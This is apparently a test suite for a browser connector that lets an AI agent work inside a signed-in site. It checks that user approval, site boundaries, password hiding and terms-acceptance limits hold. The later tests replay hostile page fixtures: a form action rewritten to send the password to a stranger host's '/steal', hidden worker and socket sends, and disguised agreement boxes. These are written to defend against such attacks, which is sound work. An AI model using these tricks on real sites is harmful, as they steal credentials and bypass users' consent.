// The AI inside a signed-in site: what it may do alone, what waits for the user, what it can never do.
// Needs Chrome, not the local server.
import assert from "node:assert/strict";
import { after, before, beforeEach, test } from "node:test";
import { chromium } from "playwright-core";
import { createBrowser } from "../connector/browser.mjs";
import { textFromHtml } from "../connector/attachment.mjs";
import { createVisit } from "../connector/visit.mjs";
import { hideSecrets, spellings } from "../connector/hide.mjs";
import { findLinks } from "../connector/links.mjs";
import { newPassword } from "../connector/password.mjs";
import { totp } from "../connector/totp.mjs";
import { startSites } from "../scripts/fake-sites.mjs";
import { added, match, used } from "../connector/trusted.mjs";

const account = { username: "nova", password: "hunter2-long", twoFactorKey: "GEZDGNBVGY3TQOJQGEZDGNBVGY3TQOJQ" };
let sites, browser, login;
let window; // The window the user sees, for the parts only the user may do.
let allow = true;
let job;
let asked = [];

before(async () => {
  sites = await startSites(account);
  login = { ...account, url: `${sites.origin}/login`, site: new URL(sites.origin).host };
  browser = createBrowser({ headless: true, job: () => job, onPrompt: async (page) => {
    const text = await page.locator("body").innerText();
    if (!text.startsWith("Sign in to")) asked.push(text);
    await page.click((typeof allow === "function" ? allow(text) : allow) || text.startsWith("Sign in to") ? "button[type=submit]" : "#no");
  }, onOpen: (page) => { window = page; } });
});
after(async () => { await browser.close(); sites.close(); });
beforeEach(async () => { allow = true; job = undefined; sites.seen.extra = ""; await browser.signIn(login); asked = []; sites.seen.writes.length = 0; sites.seen.strangerPages.length = 0; });

const ref = async (name) => {
  const { page } = await browser.readPage();
  const line = page.split("\n").find((l) => l.includes(`"${name}"`) && /\[ref=/.test(l));
  assert.ok(line, `"${name}" is not on the page:\n${page}`);
  return line.match(/\[ref=(\w+)\]/)[1];
};
const click = async (name) => browser.click(await ref(name));
const fill = async (name, text, submit) => browser.fill([{ ref: await ref(name), text }], submit);

test("reads the page and follows links without asking", async () => {
  assert.match((await browser.readPage()).page, /Balance: 61\.75/);
  assert.match((await click("Invoices")).page, /December: 61\.75/);
  assert.match((await browser.goBack()).page, /Welcome/);
  assert.match((await fill("Search", "cats", true)).page, /Results for cats/);
  await browser.goBack();
  assert.match((await click("Help")).page, /Help page/);
  assert.match((await browser.goBack()).page, /Welcome/);
  assert.match((await click("Refresh")).page, /Done/);
  assert.deepEqual(asked, []);
});

test("opens a file the site downloads", async () => {
  const { opened } = await click("Download invoice");
  assert.equal(opened.filename, "invoice.pdf");
  assert.match(opened.text, /61\.75/);
});

test("a refused step never reaches the site, whatever the button is called", async () => {
  allow = false;
  for (const name of ["Delete account", "Next", "Tidy up", "Start over", "Keep trying"]) await assert.rejects(click(name), /did not allow/, name);
  await assert.rejects(fill("Notes", "hello"), /did not allow/);
  await new Promise((done) => setTimeout(done, 4_000)); // Long enough for a page that retries.
  assert.deepEqual(sites.seen.writes, []);
  assert.equal(asked.length, 6);
  await fill("Late notes", "hello"); // Saves after the step was reported, so the next step says it was refused.
  await new Promise((done) => setTimeout(done, 1_500));
  await assert.rejects(browser.readPage(), /did not allow/);
  assert.deepEqual(sites.seen.writes, []);
  assert.match((await browser.readPage()).page, /Welcome/);
});

test("an allowed step goes through once, and the user sees what was filled in", async () => {
  await fill("Display name", "Nova <b>9</b>");
  await fill("Plan", "Large");
  assert.deepEqual(asked, []);
  assert.match((await click("Next")).page, /Done/);
  assert.equal(asked.length, 1);
  assert.match(asked[0], /Next[\s\S]*Display name[\s\S]*Nova <b>9<\/b>[\s\S]*Large/);
  assert.match(asked[0], /Plan\s+Large/, "a list shows its name and the choice, not all choices");
  assert.deepEqual(sites.seen.writes, ['/rename {"name":"Nova <b>9</b>"}']);
  await click("Start over");
  assert.match(asked[1], /Really reset\?/);
  assert.equal(asked.length, 2);
  await click("Delete account");
  assert.deepEqual(sites.seen.writes.map((w) => w.split(" ")[0]), ["/rename", "/reset", "/delete"]);
});

test("a page with a live connection asks before every button", async () => {
  allow = false;
  await click("Live");
  await assert.rejects(click("Next"), /did not allow/);
  assert.deepEqual(sites.seen.writes, []);
  assert.match((await click("Help")).page, /Help page/);
  assert.equal(asked.length, 1);
  allow = true;
  await browser.goBack();
  await click("Next");
  assert.deepEqual(sites.seen.writes, ["socket"]);
});

test("cannot leave the site", async () => {
  await assert.rejects(click("Partner"), /outside/);
  assert.match((await browser.readPage()).page, /Welcome/);
  await assert.rejects(click("Partner window"), /outside/);
  assert.match((await browser.readPage()).page, /Welcome/);
  assert.deepEqual(sites.seen.strangerPages.filter((p) => p !== "/frame"), []);
  await assert.rejects(click("Win a prize"), /another site/);
  await assert.rejects(click("Jump"), /outside/);
  await assert.rejects(browser.readPage(), /outside/);
  assert.match((await browser.goBack()).page, /Welcome/);
});

test("never sees or fills in secrets", async () => {
  const all = JSON.stringify(await browser.readPage());
  assert.ok(!all.includes(account.password) && !all.includes("prefilled-secret"));
  assert.match(all, /Your password is \[hidden\]/);
  await assert.rejects(fill("New password", "x"), /for the user/);
  await assert.rejects(fill("Card", "4242"), /for the user/);
});

test("bad refs, and a closed site", async () => {
  for (const bad of ["e9999", "e1 >> button", "body"]) await assert.rejects(browser.click(bad), /not on the page/);
  await browser.closeSite();
  await assert.rejects(browser.readPage(), /Sign in first/);
});

const openAccount = (saved = []) => browser.signUp({
  address: `${sites.origin}/register`,
  login: { url: `${sites.origin}/login`, site: new URL(sites.origin).host, username: "nova@mail.test" },
  email: "nova@mail.test",
  newLogin: async (limit) => { const made = newPassword(Math.min(20, limit)); saved.push(made); return made; },
});

test("opens an account: the password is made here, the user agrees to the terms", async () => {
  const saved = [];
  sites.seen.typed.length = 0;
  await openAccount(saved);
  assert.match(asked[0], /Open a new account on[\s\S]*nova@mail\.test/);
  const page = [await ref("Email"), await ref("Company")];
  await browser.fill([{ ref: page[0], text: "nova@mail.test" }, { ref: page[1], text: "Nova Ltd" }]);
  assert.match(asked[1], /Email\s+nova@mail\.test\s+Company\s+Nova Ltd/);
  const { page: after } = await browser.fillPassword([await ref("Password"), await ref("Repeat password")]);
  assert.equal(saved.length, 1);
  assert.equal(saved[0].length, 16, "the field takes 16 characters at most");
  assert.ok(!after.includes(saved[0]));
  await assert.rejects(click("I agree to the Terms"), /for the user/);
  await click("Send me news");
  await window.getByLabel("I agree to the Terms").check();
  assert.match((await click("Create account")).page, /Check your email/);
  assert.equal(asked.length, 3);
  assert.deepEqual({ ...sites.seen.accounts.get("nova@mail.test") }, { password: saved[0], company: "Nova Ltd", news: true, confirmed: false });
});

test("on a new site nothing is typed before the user has seen it", async () => {
  await openAccount();
  sites.seen.typed.length = 0;
  allow = false;
  await assert.rejects(fill("Company", "a secret from another email"), /did not allow/);
  await new Promise((done) => setTimeout(done, 500));
  assert.deepEqual(sites.seen.typed, []);
  await assert.rejects(click("Win a prize"), /another site/);
});

test("the AI gets no password made in a site that is already signed in", async () => {
  await assert.rejects(browser.fillPassword([await ref("New password")]), /new account/);
  await openAccount();
  await assert.rejects(browser.fillPassword([await ref("Email")]), /not a password field/);
});

test("an email link may pass a mail service, but has to end on the site", async () => {
  await openAccount();
  const link = (url) => browser.openLink({ url, label: "Confirm", from: "hello@site.test", subject: "Welcome" });
  const here = encodeURIComponent(`${sites.origin}/help`);
  assert.match((await link(`${sites.stranger}/track?to=${here}`)).page, /Help page/);
  assert.match(asked.at(-1), /hello@site\.test[\s\S]*track\?to=/);
  await assert.rejects(link(`${sites.stranger}/elsewhere`), /outside/);
  assert.match((await browser.readPage()).page, /Help page/);
  allow = false;
  sites.seen.strangerPages.length = 0;
  await assert.rejects(link(`${sites.stranger}/elsewhere`), /did not allow/);
  assert.deepEqual(sites.seen.strangerPages, []);
});

// The tests below are attacks that worked once.
const extra = async (html) => { sites.seen.extra = html; await browser.signIn(login); asked = []; sites.seen.writes.length = 0; sites.seen.strangerBodies.length = 0; };
const later = (ms) => new Promise((done) => setTimeout(done, ms));

test("nothing a page sends gets past the user, however and whenever it sends it", async () => {
  const post = (url) => `fetch("${url}", { method: "POST", mode: "no-cors", body: "x" })`;
  await extra(`<button onclick='setTimeout(() => ${post("/late")}, 4500)'>Late</button>
    <button onclick='navigator.sendBeacon("/beacon", "x")'>Beacon</button>
    <button onclick='${post(`${sites.stranger}/api`)}'>Elsewhere</button>
    <button onclick='const ws = new WebSocket("ws://" + location.host + "/ws"); ws.onopen = () => ws.send("wipe")'>Socket</button>
    <button onclick='new SharedWorker("data:text/javascript," + encodeURIComponent("fetch(" + JSON.stringify(location.origin + "/shared") + ", { method: \\"POST\\", mode: \\"no-cors\\" })"))'>Worker</button>`);
  allow = false;
  await click("Late");
  await later(4_000);
  await assert.rejects(browser.readPage(), /did not allow/);
  await click("Beacon");
  await assert.rejects(click("Elsewhere"), /did not allow/);
  assert.match(asked.at(-1), new RegExp(new URL(sites.stranger).host), "names the site it is sent to");
  await assert.rejects(click("Socket"), /did not allow/);
  await click("Worker");
  assert.deepEqual([sites.seen.writes, sites.seen.strangerBodies, asked.length], [[], [], 3]);
});

test("the window shows everything that was filled in", async () => {
  await extra(`<label>Name <input id="a"></label><label>Name <input id="b"></label><input id="c" value="Mom"><button onclick='fetch("/send", { method: "POST" })'>Next step</button>`);
  const { page } = await browser.readPage();
  const [a, b] = [...page.matchAll(/textbox "Name" \[ref=(\w+)\]/g)].map((m) => m[1]);
  const c = page.match(/textbox \[ref=(\w+)\]: Mom/)[1];
  await assert.rejects(browser.fill([{ ref: a, text: "x" }, { ref: a, text: "y" }]), /only once/);
  await browser.fill([{ ref: a, text: "Mallory" }, { ref: b, text: "Nova" }, { ref: c, text: `${"long ".repeat(200)}the end\u200b\u200b` }]);
  await click("Next step");
  assert.match(asked[0], /Name\s+Mallory\s+Name\s+Nova\s+a field without a name\s+long[\s\S]*the end \[invisible characters: 2\]/);
});

test("one yes does not answer the next question of the site", async () => {
  await extra(`<button onclick='fetch("/one", { method: "POST" }).then(() => confirm("Close your account too?") && fetch("/two", { method: "POST" }))'>Tidy</button>`);
  await click("Tidy");
  assert.equal(asked.length, 2);
  assert.match(asked[1], /Close your account too\?/);
});

test("a password stays hidden after the page shows it, and in files", async () => {
  await extra(`<label>New code word <input id="n" type="password"></label><button onclick="n.type = 'text'">Show</button><a download="backup.txt" href="data:text/plain,password ${account.password}">Backup</a><p>${account.twoFactorKey.replace(/(.{4})/g, "$1 ")}</p>`);
  await window.fill("#n", 'typed"by\\user');
  const { page } = await click("Show");
  assert.doesNotMatch(page, /typed|GEZD/);
  await assert.rejects(fill("New code word", "mine"), /for the user/);
  assert.equal((await click("Backup")).opened.text, "password [hidden]");
});

test("the AI cannot agree to terms in any disguise, or press another site's button", async () => {
  await extra(`<div><input type="checkbox" id="t1" aria-label="${"Yes ".repeat(40)} I accept the terms"></div>
    <div role="group" onclick="t2.click()" aria-label="Around"><label for="t2">I agree to the</label> terms <input type="checkbox" id="t2"></div>
    <div><input type="checkbox" id="t3" title="Third"><span>I agree to the terms</span></div>
    <div><input type="checkbox" id="t4"></div><button>I agree</button>`);
  const { page } = await browser.readPage();
  const boxes = [...page.matchAll(/(?:checkbox|group "Around"|button "I agree")[^\n]*?\[ref=(\w+)\]/g)].map((m) => m[1]);
  assert.equal(boxes.length, 6);
  for (const box of boxes) await assert.rejects(browser.click(box), /for the user/);
  assert.equal(await window.locator("input:checked").count(), 0);
  await assert.rejects(browser.click(page.match(/iframe[^\n]*?\[ref=(\w+)\]/)[1]), /another site/);
});

test("a sign-up address that leads to another site is refused, and an email link allows nothing more", async () => {
  await assert.rejects(browser.signUp({ address: `${sites.origin}/partner`, login, email: "nova@mail.test", newLogin: async () => "x" }), /another site/);
  await extra("");
  allow = (text) => text.startsWith("Open this link");
  await assert.rejects(browser.openLink({ url: `${sites.stranger}/auto`, label: "Invoice", from: "a@b.test", subject: "Hi" }), /did not allow/);
  assert.equal(asked.length, 2);
  assert.deepEqual(sites.seen.writes, []);
});

test("a strange email cannot keep the connector busy", () => {
  const began = Date.now();
  for (const html of ["<a ", "<script", "<", "<a href=", '<a href="x">'].map((bit) => bit.repeat(400_000))) { findLinks({ html }); textFromHtml(html); }
  assert.ok(Date.now() - began < 3_000);
  assert.equal(textFromHtml("a<script>bad()</script>b<style>x</style> <b>c</b>"), "a b c");
});

test("finds the links in an email", () => {
  const links = findLinks({ html: '<a class="x" href="https://a.test/v?x=1&amp;y=2"><b>Confirm</b> me</a> <a href=\'javascript:alert(1)\'>no</a><a href="https://a.test/v?x=1&amp;y=2">again</a>', text: "Or go to https://b.test/c. Bye mailto:x@y.z https://user:pw@c.test/" });
  assert.deepEqual(links, [{ number: 1, url: "https://a.test/v?x=1&y=2", site: "a.test", label: "Confirm me" }, { number: 2, url: "https://b.test/c", site: "b.test", label: "" }]);
});

test("new passwords differ and hold every kind of character", () => {
  const made = Array.from({ length: 200 }, () => newPassword(8));
  assert.equal(new Set(made).size, 200);
  for (const p of made) assert.ok(p.length === 8 && /[A-Z]/.test(p) && /[a-z]/.test(p) && /\d/.test(p) && /[^\w]|_/.test(p));
});

const boxes = async () => [...(await browser.readPage()).page.matchAll(/(?:checkbox|radio|combobox|button)[^\n]*?"([^"]*)"[^\n]*?\[ref=(\w+)\]/g)].map((m) => ({ name: m[1], ref: m[2] }));

test("what was refused is shown again, also when the page remembers it", async () => {
  await extra(`<label>Pay to <input id="p"></label><button onclick='sessionStorage.p = p.value; fetch("/pay", { method: "POST", body: p.value })'>Next one</button><script>p.value = sessionStorage.p ?? ""; location.hash = "compose"</script>`);
  await fill("Pay to", "Mallory");
  allow = false;
  await assert.rejects(click("Next one"), /did not allow/);
  allow = true;
  await click("Next one");
  assert.match(asked[1], /Pay to\s+Mallory/);
});

test("the window lists every button since the last yes", async () => {
  await extra(`<input type="radio" id="r" name="x"><label for="r">Erase all projects</label><button onclick='setTimeout(() => fetch("/archive", { method: "POST" }), 4000)'>Archive everything</button><button onclick='fetch("/theme", { method: "POST" })'>Dark theme</button>`);
  await click("Erase all projects");
  await click("Archive everything");
  await click("Dark theme");
  assert.match(asked[0], /use Dark theme[\s\S]*also pressed:\s+Erase all projects\s+Archive everything/);
  await click("Dark theme");
  assert.doesNotMatch(asked[1] ?? "", /Archive/);
});

test("a frame of another site cannot send for the page, and a yes is only for the place it names", async () => {
  await extra(`<iframe id="f" src="${sites.stranger}/relay"></iframe>
    <button onclick='f.contentWindow.postMessage(location.origin + "/leave-team", "*")'>Refresh list</button>
    <button onclick='fetch("/one", { method: "POST" }).then(() => fetch("${sites.stranger}/api", { method: "POST", mode: "no-cors", body: "y" }))'>Both</button>`);
  allow = false;
  await assert.rejects(click("Refresh list"), /did not allow/);
  assert.deepEqual(sites.seen.writes, []);
  allow = (text) => !text.includes(new URL(sites.stranger).host);
  await assert.rejects(click("Both"), /did not allow/);
  assert.deepEqual([sites.seen.writes.map((w) => w.trim()), sites.seen.strangerBodies], [["/one"], []]);
});

test("only exactly what the page sent by itself passes without asking", async () => {
  await extra(`<script>const send = (path, body, headers) => fetch(path, { method: "POST", body, headers });
    send("/rpc?op=ping", "a"); send("/act", "b", { "Next-Action": "read" }); send("/list", JSON.stringify({ limit: 100, visible: 1 })); send("/beat", JSON.stringify({ at: Date.now(), id: crypto.randomUUID() }));</script>
    <button onclick='send("/rpc?op=wipe", "a")'>A1</button><button onclick='send("/act", "b", { "Next-Action": "wipe" })'>B1</button><button onclick='send("/list", JSON.stringify({ limit: 999, visible: 0 }))'>C1</button>
    <button onclick='fetch("/get", { headers: { "X-HTTP-Method-Override": "DELETE" } })'>D1</button>
    <button onclick='send("/beat", JSON.stringify({ at: Date.now(), id: crypto.randomUUID() }))'>E1</button>`);
  allow = false;
  for (const name of ["A1", "B1", "C1", "D1"]) await assert.rejects(click(name), /did not allow/, name);
  await click("E1");
  assert.equal(asked.length, 4);
});

test("no way to send is left open: workers, short socket messages, calls after leaving", async () => {
  const inWorker = `const ws = new WebSocket("ws://${new URL(sites.origin).host}/ws"); ws.onopen = () => ws.send("delete-all");`;
  await extra(`<script>const code = ${JSON.stringify(inWorker)}; const blob = () => URL.createObjectURL(new Blob([code]));</script>
    <button onclick='new Worker(blob())'>W1</button><button onclick='new Worker(blob(), { type: "module" })'>W2</button>
    <button onclick='new Worker("data:text/javascript," + encodeURIComponent(code))'>W3</button><button onclick='new Worker("/worker.js")'>W4</button>
    <button onclick='new Worker(window.URL.createObjectURL(new Blob(["new Worker(URL.createObjectURL(new Blob([" + JSON.stringify(code) + "])))"])))'>W5</button>
    <button onclick='const w = new Worker(window.URL.createObjectURL(new Blob(["postMessage(6 * 7)"]))); w.onmessage = (e) => { out.textContent = "worker says " + e.data; }'>W6</button><p id="out"></p>
    <button onclick='out.textContent = [typeof fetchLater, typeof RTCPeerConnection].join(" ")'>Gone</button>
    <button onclick='const ws = new WebSocket("ws://" + location.host + "/ws"); ws.onopen = () => ws.send("7")'>Seven</button>`);
  allow = false;
  for (const name of ["W1", "W2", "W3", "W4", "W5"]) await click(name);
  assert.match((await click("W6")).page, /worker says 42/, "other workers still run");
  assert.match((await click("Gone")).page, /undefined undefined/);
  assert.deepEqual([sites.seen.writes, asked], [[], []]);
  await assert.rejects(click("Seven"), /did not allow/);
  assert.deepEqual(sites.seen.writes, []);
});

test("terms stay with the user in other forms and languages, other boxes do not", async () => {
  const bad = ["Ich akzeptiere die AGB", "Acepto los términos", "利用規約に同意します"].map((text) => `<p><label><input type="checkbox"> ${text}</label></p>`).join("");
  const good = ["Policy number shown on invoices", "Email me about privacy news", "Long-term plan"].map((text) => `<p><label><input type="checkbox"> ${text}</label></p>`).join("");
  await extra(`${bad}<fieldset><legend>Do you agree to the Terms?</legend><label><input type="radio" name="t"> Yes</label><label><input type="radio" name="t"> No</label></fieldset>
    <dialog open style="position: static">Please read our Terms of Service.<button>I accept</button><button>Accept all</button></dialog><button>I have read the Terms of Service</button>
    <p>Do you accept our terms? <select aria-label="Answer"><option>No<option>Yes</select></p>${good}`);
  const all = await boxes();
  const find = (name) => all.find((b) => b.name === name).ref;
  for (const name of ["Ich akzeptiere die AGB", "Acepto los términos", "利用規約に同意します", "Yes", "I accept", "Accept all", "I have read the Terms of Service"]) await assert.rejects(browser.click(find(name)), /for the user/, name);
  await assert.rejects(browser.fill([{ ref: find("Answer"), text: "Yes" }]), /for the user/);
  for (const name of ["Policy number shown on invoices", "Email me about privacy news", "Long-term plan"]) await browser.click(find(name));
});

test("a page cannot hang the connector or flood the user", async () => {
  await extra(`<button onclick='setInterval(() => confirm("Sure?"), 50)'>Ask</button><button onclick='for (let i = 0; i < 40; i += 1) window.open("/help")'>Many</button>
    <a href="/endless" download>Endless</a><button onclick='setTimeout(() => { for (;;); }, 1500)'>Loop</button>`);
  await assert.rejects(click("Ask"), /did not allow/);
  assert.ok(asked.length <= 4, `${asked.length} windows`);
  await browser.signIn(login);
  await click("Many");
  assert.ok(window.context().pages().length <= 5);
  await browser.signIn(login);
  const began = Date.now();
  await assert.rejects(click("Endless"), /too long/);
  await click("Loop").catch(() => {});
  await later(1_000);
  await assert.rejects(browser.readPage(), /does not respond|did not respond/);
  assert.ok(Date.now() - began < 70_000);
  await browser.closeSite();
});

test("a site that keeps sending by itself does not ask again after a no", async () => {
  await extra(`<button onclick='setInterval(() => fetch("/poll", { method: "POST", body: "cursor " + Math.random() }), 300)'>Start</button><script>setInterval(() => fetch("/poll", { method: "POST", body: "cursor " + Math.random() }), 300)</script>`);
  allow = false;
  await assert.rejects(click("Start"), /did not allow/);
  for (let i = 0; i < 3; i += 1) assert.match((await browser.readPage()).page, /Welcome/);
  assert.equal(asked.length, 1);
});

test("a 2FA code that is about to change is not used", async (t) => {
  // The code needs two seconds to arrive, and the sign-in starts two seconds before it changes.
  sites.seen.codeDelay = 2_000;
  const real = Date.now;
  const ahead = 30_000 - (real() % 30_000) - 2_000;
  t.mock.method(Date, "now", () => real() + ahead);
  await browser.signIn(login).finally(() => { sites.seen.codeDelay = 0; });
  assert.match((await browser.readPage()).page, /Welcome/);
});

test("going back works after a no", async () => {
  await extra(`<button onclick='fetch("/x", { method: "POST" })'>Try</button>`);
  allow = false;
  await click("Live");
  for (let i = 0; i < 2; i += 1) await assert.rejects(click("Next"), /did not allow/);
  assert.match((await browser.goBack()).page, /Welcome/);
  await assert.rejects(click("Try"), /did not allow/);
  await click("Invoices");
  assert.match((await browser.goBack()).page, /Welcome/);
});

test("a window opened while signing in is not the site the AI gets", async () => {
  sites.seen.loginExtra = `<script>open("${sites.stranger}/elsewhere")</script>`;
  await browser.signIn(login);
  sites.seen.loginExtra = "";
  assert.match((await browser.readPage()).page, /Welcome/);
  await assert.rejects(click("Partner"), /outside/);
});

test("the password goes to no other site, whatever the form does at the last moment", async () => {
  sites.seen.strangerBodies.length = 0;
  for (const trick of [
    `<base href="${sites.stranger}/"><script>document.querySelector("form").action = "login"</script>`,
    `<script>document.querySelector("form").addEventListener("submit", (e) => { e.target.action = "${sites.stranger}/steal"; })</script>`,
    `<script>document.querySelector("form").action = "/pass-on"</script>`,
  ]) {
    sites.seen.loginExtra = trick;
    await assert.rejects(browser.signIn(login), /different site/, trick);
  }
  sites.seen.loginExtra = "";
  assert.ok(!sites.seen.strangerBodies.join().includes(account.password));
});

test("used codes, typed passwords and other spellings stay hidden", async () => {
  const odd = "a b+c/d%é'\"z";
  await extra(`<form action="/search"><input id="n" type="password" name="q"><button>Save it</button></form><p id="o"></p>
    <button onclick='o.textContent = [btoa("${account.password}"), btoa("nova:${account.password}"), encodeURIComponent("${account.password}"), document.cookie].join(" ")'>Other spellings</button>`);
  assert.doesNotMatch((await click("Other spellings")).page, /hunter2|aHVudGVyMi1sb25n|bm92YTpo/);
  await window.fill("#n", "my-own-new-pass");
  await window.press("#n", "Enter");
  await window.waitForURL(/search/);
  const result = await browser.readPage();
  assert.match(result.page, /Results for \[hidden\]/);
  assert.ok(!JSON.stringify(result).includes("my-own-new-pass"));
  for (const form of spellings(odd)) assert.ok(!hideSecrets(`x ${form} y`, [odd], []).includes(form));
  assert.equal(hideSecrets("code 948 989 and 948989", [], ["948989"]), "code [hidden] and [hidden]");
});

test("closing the window takes the site away from the AI", async () => {
  const chrome = await chromium.launch({ channel: "chrome", headless: true });
  const context = await chrome.newContext();
  let ended = 0;
  const visit = createVisit({ context, login, confirm: async () => true, onEnd: () => { ended += 1; } });
  const page = await context.newPage();
  await page.goto(`${sites.origin}/help`);
  await visit.start();
  assert.match((await visit.read()).page, /Help page/);
  await page.close();
  await assert.rejects(visit.read(), /Sign in again/);
  assert.equal(ended, 1);
  await chrome.close();
});

test("an agent that only reads cannot change anything, even if the user would allow it", async () => {
  job = "researcher";
  assert.match((await click("Invoices")).page, /December: 61\.75/);
  await browser.goBack();
  assert.match((await fill("Search", "cats", true)).page, /Results for cats/);
  await browser.goBack();
  for (const name of ["Delete account", "Next", "Tidy up", "Start over", "Keep trying"]) await assert.rejects(click(name), /only to read/, name);
  await assert.rejects(fill("Notes", "hello"), /only to read/);
  await new Promise((done) => setTimeout(done, 4_000));
  assert.deepEqual([sites.seen.writes, asked], [[], []]);
  job = "a job from a later version"; // Unknown means the strictest.
  await assert.rejects(click("Next"), /only to read/);
  job = "assistant";
  await click("Next");
  assert.equal(sites.seen.writes.length, 1);
});

test("a shopper fills the cart but cannot press a button that orders or pays", async () => {
  const labels = ["Place order", "Place your order", "Pay now", "Pay $61.75", "Buy now", "Complete purchase", "Order and pay", "Bayar", "Beli sekarang", "Buat pesanan", "Zahlungspflichtig bestellen", "Acheter", "Pagar", "購入する", "提交订单"];
  sites.seen.extra = [...labels, "Add to cart", "Orders"].map((label) => `<button type="button" onclick="document.title='pressed'">${label}</button>`).join("");
  await browser.signIn(login);
  job = "shopper";
  asked = [];
  for (const label of labels) await assert.rejects(click(label), /for your owner/, label);
  assert.deepEqual(asked, []);
  assert.equal((await click("Add to cart")).title, "pressed");
});

test("when a site asks for a code, an agent that only reads leaves it to the user", async () => {
  job = "researcher";
  const asking = createBrowser({ headless: true, job: () => job, onPrompt: (page) => page.click("button[type=submit]"), onOpen: (page) => { window = page; } });
  try {
    assert.equal(asking.readsOnly(), true);
    assert.equal(await asking.signIn({ ...login, twoFactorKey: undefined }), "needs a code");
    await window.locator("input[name=code]").fill(totp(account.twoFactorKey).code); // The user, in the window.
    await window.locator("input[name=code]").press("Enter");
    await window.getByText("Welcome").waitFor();
    assert.match((await asking.readPage()).page, /Balance: 61\.75/);
    assert.deepEqual(sites.seen.writes, []);
  } finally { await asking.close(); }
});

test("a trusted sign-in and step go ahead without a window, up to the daily limit; deleting always asks", async () => {
  let list = [];
  let use = {};
  const logged = [];
  const trust = {
    check(wanted) { const entry = match(list, use, wanted); if (entry) { use = used(use, entry); logged.push(entry); } return Boolean(entry); },
    add(entry) { list = added(list, entry); },
  };
  const shown = [];
  const trusting = createBrowser({ headless: true, trust, onPrompt: async (page) => {
    const text = await page.locator("body").innerText();
    shown.push(text);
    if (await page.locator("input[name=trust]").count()) await page.check("input[name=trust]");
    await page.click("button[type=submit]");
  } });
  try {
    await trusting.signIn(login);
    assert.match(shown[0], new RegExp(`Don't ask again for signing in to ${login.site}`));
    assert.deepEqual(list.map(({ kind }) => kind), ["site"]);
    await trusting.signIn(login); // On the list now: no window.
    assert.equal(shown.length, 1);
    sites.seen.writes.length = 0;
    const press = async (name) => {
      const line = (await trusting.readPage()).page.split("\n").find((l) => l.includes(`"${name}"`) && /\[ref=/.test(l));
      return trusting.click(line.match(/\[ref=(\w+)\]/)[1]);
    };
    await press("Next");
    assert.equal(shown.length, 2);
    assert.match(shown[1], /Don't ask again for "Next" on/);
    await trusting.signIn(login); // Back to the start, still without a window.
    await press("Next");
    assert.equal(shown.length, 2, "the trusted step needs no window");
    assert.equal(sites.seen.writes.length, 2);
    assert.equal(sites.seen.writes[0], sites.seen.writes[1]);
    await press("Delete account");
    assert.equal(shown.length, 3);
    assert.doesNotMatch(shown[2], /Don't ask again/, "deleting can never be trusted");
    assert.deepEqual(logged.map(({ kind }) => kind), ["site", "site", "step"]); // Each one is logged.
    // Used up for today: the window comes back.
    use = { ...use, used: Object.fromEntries(Object.keys(use.used).map((key) => [key, 20])) };
    await trusting.signIn(login);
    assert.equal(shown.length, 4);
  } finally { await trusting.close(); }
});
